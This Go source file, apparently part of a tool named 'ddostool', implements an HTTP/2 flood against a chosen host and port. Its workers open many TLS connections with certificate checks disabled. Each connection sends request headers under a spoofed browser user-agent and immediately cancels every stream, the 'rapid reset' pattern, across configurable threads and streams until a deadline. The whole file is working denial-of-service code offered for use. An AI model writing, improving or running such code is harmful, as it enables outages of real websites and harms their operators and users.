// Cr. Vanterion
package h2flood

import (
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"

	"ddostool/internal/preset"
	"ddostool/internal/stats"
)

func Run(ctx context.Context, host, port string, dur int, thr, streams int, st *stats.Job) error {
	if thr <= 0 {
		thr = preset.Current.H2Threads
	}
	if streams <= 0 {
		streams = preset.Current.H2Streams
	}
	addr := net.JoinHostPort(host, port)
	fmt.Printf("  [h2] target=%s threads=%d streams/conn=%d\n", addr, thr, streams)

	var deadline time.Time
	if dur > 0 {
		deadline = time.Now().Add(time.Duration(dur) * time.Second)
	}

	var wg sync.WaitGroup
	var sent, errs atomic.Int64
	for t := 0; t < thr; t++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			h2Worker(ctx, host, addr, streams, deadline, &sent, &errs)
		}()
	}

	done := make(chan struct{})
	go func() {
		t := time.NewTicker(1 * time.Second)
		defer t.Stop()
		for {
			select {
			case <-t.C:
				st.Sent.Store(sent.Load())
				st.Errors.Store(errs.Load())
			case <-done:
				return
			case <-ctx.Done():
				return
			}
		}
	}()
	wg.Wait()
	close(done)
	st.Sent.Store(sent.Load())
	st.Errors.Store(errs.Load())
	return nil
}

func h2Worker(ctx context.Context, host, addr string, streamsPerConn int,
	deadline time.Time, sent, errs *atomic.Int64) {
	headerBlock := buildHeaders(host)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !deadline.IsZero() && time.Now().After(deadline) {
			return
		}
		if err := oneConn(ctx, addr, host, headerBlock, streamsPerConn, deadline, sent, errs); err != nil {
			errs.Add(1)
			select {
			case <-ctx.Done():
				return
			case <-time.After(200 * time.Millisecond):
			}
		}
	}
}

func buildHeaders(host string) []byte {
	var buf bytes.Buffer
	enc := hpack.NewEncoder(&buf)
	enc.WriteField(hpack.HeaderField{Name: ":method", Value: "GET"})
	enc.WriteField(hpack.HeaderField{Name: ":path", Value: "/"})
	enc.WriteField(hpack.HeaderField{Name: ":scheme", Value: "https"})
	enc.WriteField(hpack.HeaderField{Name: ":authority", Value: host})
	enc.WriteField(hpack.HeaderField{Name: "user-agent", Value: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36"})
	enc.WriteField(hpack.HeaderField{Name: "accept", Value: "*/*"})
	enc.WriteField(hpack.HeaderField{Name: "accept-language", Value: "en-US,en;q=0.9"})
	enc.WriteField(hpack.HeaderField{Name: "accept-encoding", Value: "gzip, deflate, br"})
	return buf.Bytes()
}

func oneConn(ctx context.Context, addr, serverName string, headerBlock []byte,
	streamsPerConn int, deadline time.Time, sent, errs *atomic.Int64) error {

	dialer := &net.Dialer{Timeout: 5 * time.Second}
	rawConn, err := dialer.DialContext(ctx, "tcp", addr)
	if err != nil {
		return err
	}
	tlsConn := tls.Client(rawConn, &tls.Config{
		ServerName:         serverName,
		InsecureSkipVerify: true,
		NextProtos:         []string{"h2"},
	})
	if err := tlsConn.HandshakeContext(ctx); err != nil {
		rawConn.Close()
		return err
	}
	if tlsConn.ConnectionState().NegotiatedProtocol != "h2" {
		tlsConn.Close()
		return fmt.Errorf("no h2")
	}

	framer := http2.NewFramer(tlsConn, tlsConn)
	framer.SetMaxReadFrameSize(1 << 20)

	if _, err := tlsConn.Write([]byte(http2.ClientPreface)); err != nil {
		tlsConn.Close()
		return err
	}
	if err := framer.WriteSettings(
		http2.Setting{ID: http2.SettingInitialWindowSize, Val: 1 << 30},
		http2.Setting{ID: http2.SettingMaxConcurrentStreams, Val: 1000},
	); err != nil {
		tlsConn.Close()
		return err
	}

	// drain server frames — avoid TCP backpressure
	done := make(chan struct{})
	go func() {
		defer close(done)
		for {
			if _, err := framer.ReadFrame(); err != nil {
				return
			}
		}
	}()

	sid := uint32(1)
	issued := 0
	for issued < streamsPerConn {
		select {
		case <-ctx.Done():
			tlsConn.Close()
			return nil
		default:
		}
		if !deadline.IsZero() && time.Now().After(deadline) {
			break
		}
		if err := framer.WriteHeaders(http2.HeadersFrameParam{
			StreamID:      sid,
			BlockFragment: headerBlock,
			EndHeaders:    true,
			EndStream:     false,
		}); err != nil {
			break
		}
		if err := framer.WriteRSTStream(sid, http2.ErrCodeCancel); err != nil {
			break
		}
		sent.Add(1)
		issued++
		sid += 2
		if sid > 0x7fffffff {
			break
		}
	}
	_ = framer.WriteGoAway(sid, http2.ErrCodeNo, nil)
	tlsConn.Close()
	<-done
	return nil
}
